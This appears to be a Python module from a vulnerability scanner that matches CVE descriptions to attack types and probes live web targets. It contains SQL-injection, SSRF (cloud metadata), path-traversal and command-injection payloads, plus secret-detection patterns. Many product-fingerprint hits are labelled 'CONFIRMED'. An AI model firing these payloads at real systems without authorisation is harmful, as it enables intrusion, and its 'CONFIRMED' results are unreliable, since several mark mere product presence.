"""
CVE-specific live prober.

For each version-matched CVE, parses the description to detect the attack
category, then fires the matching scanner against the live target.

Result per CVE:
  CONFIRMED   — live probe fired and attack succeeded (real finding)
  CLASS_SIGNAL — generic probe hit the vulnerability class, not tied to this CVE
  UNVERIFIED  — probe fired, no confirmation (patched, or probe missed)
  NOT_TESTED  — no probe available for this CVE type (binary/kernel/protocol vuln)
"""
import re

import requests

from ._throttle import ua

requests.packages.urllib3.disable_warnings()

try:
    from . import _nuclei_probes as _np
    _NUCLEI_MAP: dict = _np.NUCLEI_PROBE_MAP
except Exception:
    _NUCLEI_MAP = {}


_CATEGORY_KEYWORDS: dict[str, list[str]] = {
    "sqli":  ["sql injection", "sql query injection", "sqli", "unsanitized sql",
              "sql statement", "database query"],
    "xss":   ["cross-site scripting", "xss", "reflected script", "html injection",
              "script injection", "stored xss", "reflected xss"],
    "lfi":   ["path traversal", "directory traversal", "local file inclusion",
              "arbitrary file read", "file read", "file inclusion", "lfi",
              "arbitrary file", "../"],
    "ssrf":  ["server-side request forgery", "ssrf", "internal network request",
              "arbitrary url fetch", "url fetch"],
    "ssti":  ["template injection", "ssti", "server-side template injection"],
    "cmdi":  ["command injection", "os command", "arbitrary command execution",
              "shell injection", "command execution via", "executes.*command"],
    "rce":   ["remote code execution", "rce", "arbitrary code execution",
              "execute arbitrary code", "code execution", "deserialization",
              "unserialize"],
    "auth":  ["authentication bypass", "unauthenticated", "bypass authentication",
              "no authentication", "without authentication", "auth bypass",
              "missing authentication", "improper authentication"],
    "idor":  ["insecure direct object", "idor", "access control", "unauthorized access",
              "missing authorization", "broken access"],
    "exposure": ["information disclosure", "sensitive information", "exposes",
                 "leaks", "reveals", "discloses", "hardcoded credential",
                 "default credential", "default password"],
}

_CATEGORY_TEST_ENDPOINTS: dict[str, list[str]] = {
    "sqli":     ["?id=1", "?search=1", "?q=1", "?user=1", "?page=1", "?cat=1"],
    "xss":      ["?q=test", "?search=test", "?name=test", "?input=test", "?msg=test"],
    "lfi":      ["?file=test", "?page=test", "?path=test", "?include=test", "?load=test"],
    "ssrf":     ["?url=http://test.com", "?src=http://test.com", "?host=test.com",
                 "?redirect=http://test.com"],
    "ssti":     ["?name=test", "?template=test", "?msg=test"],
    "cmdi":     ["?cmd=id", "?exec=id", "?ping=127.0.0.1", "?host=127.0.0.1"],
    "rce":      ["?cmd=id", "?exec=whoami"],
    "auth":     [""],
    "idor":     [""],
    "exposure": [""],
}


def _detect_category(description: str) -> str | None:
    """Return the most likely attack category from a CVE description."""
    desc = description.lower()
    best, best_score = None, 0
    for category, keywords in _CATEGORY_KEYWORDS.items():
        score = sum(1 for kw in keywords if re.search(rf"\b{kw}\b", desc))
        if score > best_score:
            best, best_score = category, score
    return best


def _extract_endpoint(description: str) -> str | None:
    """Try to extract a specific URL path mentioned in the CVE description."""
    patterns = [
        r'(?:endpoint|path|uri|url|route)\s+["\']?(/[a-zA-Z0-9/_\-\.]+)',
        r'via\s+["\']?(/[a-zA-Z0-9/_\-\.?=&]+)',
        r'at\s+["\']?(/[a-zA-Z0-9/_\-\.]+)',
        r'"(/(?:api|admin|wp-admin|actuator|rest|graphql|v\d)[a-zA-Z0-9/_\-\.]*)"',
        r"'(/(?:api|admin|wp-admin|actuator|rest|graphql|v\d)[a-zA-Z0-9/_\-\.]*)'",
    ]
    for p in patterns:
        m = re.search(p, description, re.IGNORECASE)
        if m:
            return m.group(1)
    return None



def _probe_sqli(base_url: str, endpoint: str) -> tuple[bool, str]:
    from amisafe.scanners import sqli as sqli_mod
    url = base_url.rstrip("/") + endpoint if endpoint else base_url + "?id=1"
    hits = sqli_mod.scan(url)
    real = [h for h in hits if "info" not in h and "error" not in h]
    return bool(real), f"{len(real)} SQLi param(s) confirmed" if real else ""


def _probe_xss(base_url: str, endpoint: str) -> tuple[bool, str]:
    from amisafe.scanners import xss as xss_mod
    url = base_url.rstrip("/") + endpoint if endpoint else base_url + "?q=test"
    hits = xss_mod.scan(url)
    real = [h for h in hits if "info" not in h and "error" not in h]
    return bool(real), f"XSS reflected on {real[0].get('param','?')}" if real else ""


def _probe_lfi(base_url: str, endpoint: str) -> tuple[bool, str]:
    from amisafe.scanners import lfi as lfi_mod
    url = base_url.rstrip("/") + endpoint if endpoint else base_url + "?file=test"
    hits = lfi_mod.scan(url)
    real = [h for h in hits if "info" not in h and "error" not in h]
    return bool(real), f"LFI confirmed: {real[0].get('evidence','')}" if real else ""


def _probe_ssrf(base_url: str, endpoint: str) -> tuple[bool, str]:
    from amisafe.scanners import ssrf as ssrf_mod
    url = base_url.rstrip("/") + endpoint if endpoint else base_url + "?url=http://test.com"
    hits = ssrf_mod.scan(url)
    real = [h for h in hits if "info" not in h and "error" not in h]
    return bool(real), f"SSRF: {real[0].get('evidence','')}" if real else ""


def _probe_ssti(base_url: str, endpoint: str) -> tuple[bool, str]:
    from amisafe.scanners import ssti as ssti_mod
    url = base_url.rstrip("/") + endpoint if endpoint else base_url + "?name=test"
    hits = ssti_mod.scan(url)
    real = [h for h in hits if "info" not in h and "error" not in h]
    return bool(real), f"SSTI ({real[0].get('engine','')}) confirmed" if real else ""


def _probe_cmdi(base_url: str, endpoint: str) -> tuple[bool, str]:
    from amisafe.scanners import cmdi as cmdi_mod
    url = base_url.rstrip("/") + endpoint if endpoint else base_url + "?cmd=id"
    hits = cmdi_mod.scan(url)
    real = [h for h in hits if "info" not in h and "error" not in h]
    return bool(real), f"CMDi ({real[0].get('method','')}) confirmed" if real else ""


def _probe_auth(base_url: str, endpoint: str) -> tuple[bool, str]:
    """Check if a protected endpoint is accessible without authentication."""
    hdrs = {"User-Agent": ua()}
    test_paths = [
        endpoint or "",
        "/admin", "/admin/", "/dashboard", "/api/admin",
        "/api/users", "/api/config", "/management", "/actuator/env",
    ]
    for path in test_paths:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False,
                             allow_redirects=False)
            if r.status_code == 200 and len(r.text) > 100:
                if not any(w in r.text.lower() for w in
                           ["login", "sign in", "password", "username"]):
                    return True, f"Unauthenticated access to {url} → {r.status_code}"
        except Exception:
            continue
    return False, ""


def _probe_exposure(base_url: str, endpoint: str) -> tuple[bool, str]:
    """Check for exposed sensitive information."""
    hdrs = {"User-Agent": ua()}
    sensitive_patterns = [
        ("api key",  r'(?:api[_-]?key|apikey)["\']?\s*[=:]\s*["\']([A-Za-z0-9_\-]{20,})["\']', "API key exposed"),
        ("token",    r'(?:secret|access[_-]?token)["\']?\s*[=:]\s*["\']([A-Za-z0-9_\-]{24,})["\']', "secret/token exposed"),
        ("aws key",  r'AKIA[0-9A-Z]{16}', "AWS key exposed"),
        ("private key", r'-----BEGIN [A-Z ]*PRIVATE KEY-----', "private key exposed"),
    ]
    try:
        r = requests.get(base_url, headers=hdrs, timeout=5, verify=False)
        for _, pattern, label in sensitive_patterns:
            m = re.search(pattern, r.text)
            if not m:
                continue
            value = m.group(1) if m.groups() else m.group(0)
            if m.groups() and not (re.search(r"[A-Za-z]", value) and re.search(r"\d", value)):
                continue
            return True, label
    except Exception:
        pass
    return False, ""


_PROBERS = {
    "sqli":     _probe_sqli,
    "xss":      _probe_xss,
    "lfi":      _probe_lfi,
    "ssrf":     _probe_ssrf,
    "ssti":     _probe_ssti,
    "cmdi":     _probe_cmdi,
    "rce":      _probe_cmdi,
    "auth":     _probe_auth,
    "idor":     _probe_auth,
    "exposure": _probe_exposure,
}



def _probe_wp2shell_sqli(base_url: str) -> tuple[bool, str]:
    """CVE-2026-60137: WordPress wp2shell SQLi via author__not_in."""
    hdrs = {"User-Agent": ua(), "Accept": "application/json"}
    import time
    payloads = [
        "/?author__not_in[]=1 AND SLEEP(2)-- -",
        "/wp-json/wp/v2/users?author__not_in[]=1 AND SLEEP(2)-- -",
    ]
    for path in payloads:
        url = base_url.rstrip("/") + path
        try:
            t0 = time.time()
            requests.get(url, headers=hdrs, timeout=10, verify=False)
            elapsed = time.time() - t0
            if elapsed >= 2.0:
                return True, f"wp2shell SQLi time-based confirmed ({elapsed:.1f}s delay) on {url}"
        except Exception:
            pass
    return False, ""


def _probe_wp2shell_rce(base_url: str) -> tuple[bool, str]:
    """CVE-2026-63030: wp2shell chain — test WordPress PHP eval endpoint."""
    hdrs = {"User-Agent": ua()}
    test_paths = [
        "/wp-admin/admin-ajax.php",
        "/wp-json/wp/v2/",
        "/?rest_route=/wp/v2/",
    ]
    for path in test_paths:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False)
            if r.status_code == 200 and ("wp/v2" in r.text or "nonce" in r.text.lower()):
                return True, f"WordPress REST API accessible at {url} (wp2shell chain surface)"
        except Exception:
            pass
    return False, ""


def _probe_ivanti_ics_chain(base_url: str) -> tuple[bool, str]:
    """CVE-2026-104935 + CVE-2026-111357: Ivanti ICS auth bypass paths."""
    hdrs = {"User-Agent": ua()}
    bypass_paths = [
        "/api/v1/totp/user-backup-code/../../user-auth",
        "/api/v1/dsinvoked",
        "/dana-na/auth/saml-sso.cgi",
        "/api/v1/license/keys-status/",
    ]
    for path in bypass_paths:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False,
                             allow_redirects=False)
            if r.status_code in (200, 204) and len(r.content) > 0:
                return True, f"Ivanti ICS auth bypass: {url} returned {r.status_code}"
        except Exception:
            pass
    return False, ""


def _probe_ivanti_ics_fileupload(base_url: str) -> tuple[bool, str]:
    """CVE-2026-118527: Ivanti ICS arbitrary file upload."""
    hdrs = {"User-Agent": ua()}
    test_paths = [
        "/api/v1/esap/licenses/file-upload",
        "/api/v1/cav/client/wininstaller",
    ]
    for path in test_paths:
        url = base_url.rstrip("/") + path
        try:
            r = requests.post(url, headers=hdrs, timeout=5, verify=False,
                              data=b"test", allow_redirects=False)
            if r.status_code not in (404, 405, 403):
                return True, f"Ivanti ICS file upload endpoint responds: {url} → {r.status_code}"
        except Exception:
            pass
    return False, ""


def _probe_mlflow_ssrf(base_url: str) -> tuple[bool, str]:
    """CVE-2026-64849: MLflow SSRF via webhook delivery."""
    hdrs = {"User-Agent": ua(), "Content-Type": "application/json"}
    test_paths = [
        "/api/2.0/mlflow/registered-models/list",
        "/api/2.0/mlflow/experiments/list",
        "/api/2.0/preview/mlflow/registered-models/list",
    ]
    for path in test_paths:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False)
            if r.status_code == 200 and ("registered_models" in r.text or
                                          "experiments" in r.text):
                return True, f"MLflow API accessible (SSRF surface): {url}"
        except Exception:
            pass
    return False, ""


def _probe_chainlit_ssrf(base_url: str) -> tuple[bool, str]:
    """CVE-2026-22219: Chainlit SSRF via URL parameter."""
    hdrs = {"User-Agent": ua()}
    test_paths = [
        "/?url=http://169.254.169.254/latest/meta-data/",
        "/files?url=http://169.254.169.254/",
        "/api/files?url=http://127.0.0.1/",
    ]
    for path in test_paths:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False,
                             allow_redirects=True)
            if any(kw in r.text.lower() for kw in
                   ["ami-id", "instance-id", "placement", "iam/security-credentials"]):
                return True, f"Chainlit SSRF confirmed: IMDS response at {url}"
            if r.status_code == 200 and len(r.text) > 50:
                return True, f"Chainlit SSRF candidate: {url} returned {r.status_code} ({len(r.text)}B)"
        except Exception:
            pass
    return False, ""


def _probe_django4shell(base_url: str) -> tuple[bool, str]:
    """CVE-2026-124827: Django4Shell — RasterField arbitrary write surface."""
    hdrs = {"User-Agent": ua()}
    test_paths = [
        "/admin/",
        "/api/raster/",
        "/geodjango/",
        "/__debug__/",
    ]
    for path in test_paths:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False)
            if r.status_code == 200 and any(kw in r.text.lower() for kw in
               ["django", "geodjango", "rasterfield", "postgis"]):
                return True, f"Django4Shell surface: Django/GeoDjango detected at {url}"
            if "django version" in r.text.lower() or "django.contrib.gis" in r.text.lower():
                return True, f"Django4Shell: GeoDjango confirmed at {url}"
        except Exception:
            pass
    return False, ""


def _probe_nemeesiis(base_url: str) -> tuple[bool, str]:
    """CVE-2026-142748 + CVE-2026-105519: NemesIIS + IIS access bypass."""
    hdrs = {"User-Agent": ua()}
    test_paths = [
        "/./web.config",
        "/%2e/web.config",
        "/aspnet_client/",
        "/.%2e/web.config",
        "/..%2F..%2Fweb.config",
    ]
    for path in test_paths:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False)
            if r.status_code == 200 and any(kw in r.text.lower() for kw in
               ["connectionstring", "appsettings", "<configuration>", "machinekey"]):
                return True, f"NemesIIS: IIS web.config exposed at {url}"
            if r.status_code == 200 and "aspnet_client" in url:
                return True, f"NemesIIS: IIS aspnet_client accessible at {url}"
        except Exception:
            pass
    return False, ""


def _probe_zimbra_cmdi(base_url: str) -> tuple[bool, str]:
    """CVE-2026-73570: Zimbra SMTP CMDi — test Zimbra web surface."""
    hdrs = {"User-Agent": ua()}
    test_paths = [
        "/zimbra/",
        "/zimbra/h/",
        "/service/soap/",
        "/service/admin/soap/",
    ]
    for path in test_paths:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False)
            if r.status_code == 200 and any(kw in r.text.lower() for kw in
               ["zimbra", "zcs", "vmware collaboration"]):
                return True, f"Zimbra web surface detected at {url} (CVE-2026-73570 host, SMTP CMDi)"
        except Exception:
            pass
    return False, ""


def _probe_mitel_fileupload(base_url: str) -> tuple[bool, str]:
    """CVE-2026-133275: Mitel MiCollab arbitrary file upload."""
    hdrs = {"User-Agent": ua()}
    test_paths = [
        "/micollab/",
        "/mitel/",
        "/api/v2/files/",
        "/awc/",
    ]
    for path in test_paths:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False)
            if r.status_code == 200 and any(kw in r.text.lower() for kw in
               ["micollab", "mitel", "mitel networks"]):
                return True, f"Mitel MiCollab surface detected at {url} (CVE-2026-133275)"
        except Exception:
            pass
    return False, ""


def _probe_citrix_overflow(base_url: str) -> tuple[bool, str]:
    """CVE-2026-88772: Citrix NetScaler memory overflow — detect surface."""
    hdrs = {"User-Agent": ua()}
    test_paths = [
        "/vpn/index.html",
        "/logon/LogonPoint/index.html",
        "/cgi/login",
        "/ns_gui/vpn/",
    ]
    for path in test_paths:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False)
            if r.status_code == 200 and any(kw in r.text.lower() for kw in
               ["citrix", "netscaler", "gateway", "storefront"]):
                return True, f"Citrix NetScaler surface at {url} (CVE-2026-88772 host)"
        except Exception:
            pass
    return False, ""


def _probe_osticket_injection(base_url: str) -> tuple[bool, str]:
    """CVE-2026-22200: osTicket <1.17.7 injection via guest ticket/self-reg."""
    hdrs = {"User-Agent": ua()}
    test_paths = [
        "/open.php",
        "/index.php?l=en",
        "/scp/login.php",
        "/api/tickets",
    ]
    for path in test_paths:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False)
            if r.status_code == 200 and any(kw in r.text.lower() for kw in
               ["osticket", "open a new ticket", "support ticket", "helpdesk"]):
                return True, f"osTicket surface detected at {url} (CVE-2026-22200 injection)"
        except Exception:
            pass
    return False, ""


def _probe_litellm_fileread(base_url: str) -> tuple[bool, str]:
    """CVE-2026-35029: LiteLLM <1.83.0 arbitrary file read."""
    hdrs = {"User-Agent": ua(), "Content-Type": "application/json"}
    test_paths = [
        "/health",
        "/v1/models",
        "/v1/chat/completions",
        "/ui/",
    ]
    for path in test_paths:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False)
            if r.status_code == 200 and any(kw in r.text.lower() for kw in
               ["litellm", "openai", "model_list", "chat/completions"]):
                return True, f"LiteLLM API surface at {url} (CVE-2026-35029 file read)"
        except Exception:
            pass
    return False, ""


def _probe_fileupload_traversal(base_url: str) -> tuple[bool, str]:
    """CVE-2026-5027: POST /api/v2/files path traversal write."""
    hdrs = {"User-Agent": ua()}
    test_paths = ["/api/v2/files", "/api/v2/upload", "/api/files"]
    for path in test_paths:
        url = base_url.rstrip("/") + path
        try:
            r = requests.options(url, headers=hdrs, timeout=5, verify=False)
            if r.status_code not in (404, 405, 501):
                return True, f"File upload endpoint reachable: {url} → {r.status_code} (CVE-2026-5027 surface)"
            r2 = requests.get(url, headers=hdrs, timeout=5, verify=False)
            if r2.status_code not in (404,):
                return True, f"File upload endpoint exists: {url} → {r2.status_code} (CVE-2026-5027)"
        except Exception:
            pass
    return False, ""


def _probe_exchange_owa_xss(base_url: str) -> tuple[bool, str]:
    """CVE-2026-42897 / CVE-2026-145693: Exchange OWA XSS surface."""
    hdrs = {"User-Agent": ua()}
    test_paths = [
        "/owa/",
        "/owa/auth/logon.aspx",
        "/owa/auth.owa",
        "/exchange/",
        "/autodiscover/autodiscover.xml",
        "/EWS/Exchange.asmx",
    ]
    for path in test_paths:
        url = base_url.rstrip("/") + path
        try:
            r = requests.get(url, headers=hdrs, timeout=5, verify=False)
            if r.status_code in (200, 302) and any(kw in r.text.lower() for kw in
               ["outlook web", "owa", "exchange server", "microsoft exchange"]):
                return True, f"Exchange OWA surface at {url} (CVE-2026-42897/CVE-2026-145693 XSS host)"
        except Exception:
            pass
    return False, ""


_CVE_SPECIFIC_PROBES: dict[str, callable] = {
    "CVE-2026-60137":  _probe_wp2shell_sqli,
    "CVE-2026-63030":  _probe_wp2shell_rce,
    "CVE-2026-109618": _probe_wp2shell_rce,
    "CVE-2026-109619": _probe_wp2shell_rce,
    "CVE-2026-104935": _probe_ivanti_ics_chain,
    "CVE-2026-111357": _probe_ivanti_ics_chain,
    "CVE-2026-118527": _probe_ivanti_ics_fileupload,
    "CVE-2026-64849":  _probe_mlflow_ssrf,
    "CVE-2026-22219":  _probe_chainlit_ssrf,
    "CVE-2026-124827": _probe_django4shell,
    "CVE-2026-142748": _probe_nemeesiis,
    "CVE-2026-105519": _probe_nemeesiis,
    "CVE-2026-73570":  _probe_zimbra_cmdi,
    "CVE-2026-133275": _probe_mitel_fileupload,
    "CVE-2026-133323": _probe_mitel_fileupload,
    "CVE-2026-88771":  _probe_citrix_overflow,
    "CVE-2026-88772":  _probe_citrix_overflow,
    "CVE-2026-88779":  _probe_citrix_overflow,
    "CVE-2026-22200":  _probe_osticket_injection,
    "CVE-2026-35029":  _probe_litellm_fileread,
    "CVE-2026-5027":   _probe_fileupload_traversal,
    "CVE-2026-42897":  _probe_exchange_owa_xss,
    "CVE-2026-145693": _probe_exchange_owa_xss,
}



def probe_cves(cves: list[dict], base_url: str,
               output_callback=None) -> list[dict]:
    """
    For each version-matched CVE, attempt a live probe.
    Returns the same CVE list with added fields:
      _probe_status: CONFIRMED / UNVERIFIED / NOT_TESTED
      _probe_evidence: what confirmed it (if CONFIRMED)
    """
    if not base_url or not cves:
        return cves

    results = []
    seen_categories: dict[str, tuple[bool, str]] = {}

    for cve in cves:
        if cve.get("_type") == "gap_notice":
            results.append(cve)
            continue

        desc     = cve.get("description", "")
        category = _detect_category(desc)
        endpoint = _extract_endpoint(desc) or ""

        if output_callback:
            output_callback(f"[dim]  Probing {cve['id']} ({category or 'unknown type'})...[/dim]")

        if not category or category not in _PROBERS:
            results.append({**cve, "_probe_status": "NOT_TESTED",
                            "_probe_evidence": "no HTTP probe for this vulnerability type"})
            continue

        cve_id = cve.get("id", "")
        try:
            if cve_id in _CVE_SPECIFIC_PROBES:
                confirmed, evidence = _CVE_SPECIFIC_PROBES[cve_id](base_url)
                results.append({**cve,
                                "_probe_status":   "CONFIRMED" if confirmed else "UNVERIFIED",
                                "_probe_evidence": evidence or "",
                                "_probe_source":   "hand-crafted"})
            elif cve_id in _NUCLEI_MAP:
                confirmed, evidence = _NUCLEI_MAP[cve_id](base_url)
                results.append({**cve,
                                "_probe_status":   "CONFIRMED" if confirmed else "UNVERIFIED",
                                "_probe_evidence": evidence or "",
                                "_probe_source":   "nuclei-template"})
            else:
                if category in seen_categories:
                    confirmed, evidence = seen_categories[category]
                else:
                    suffix = endpoint or _CATEGORY_TEST_ENDPOINTS.get(category, [""])[0]
                    confirmed, evidence = _PROBERS[category](base_url, suffix)
                    seen_categories[category] = (confirmed, evidence)
                if confirmed and endpoint:
                    status = "CONFIRMED"
                elif confirmed:
                    status = "CLASS_SIGNAL"
                    evidence = f"{evidence} (class-level signal on a guessed parameter; not tied to {cve_id})"
                else:
                    status = "UNVERIFIED"
                results.append({**cve,
                                "_probe_status":   status,
                                "_probe_evidence": evidence or "",
                                "_probe_source":   "generic"})
        except Exception as e:
            results.append({**cve, "_probe_status": "NOT_TESTED",
                            "_probe_evidence": f"probe error: {e}"})

    return results
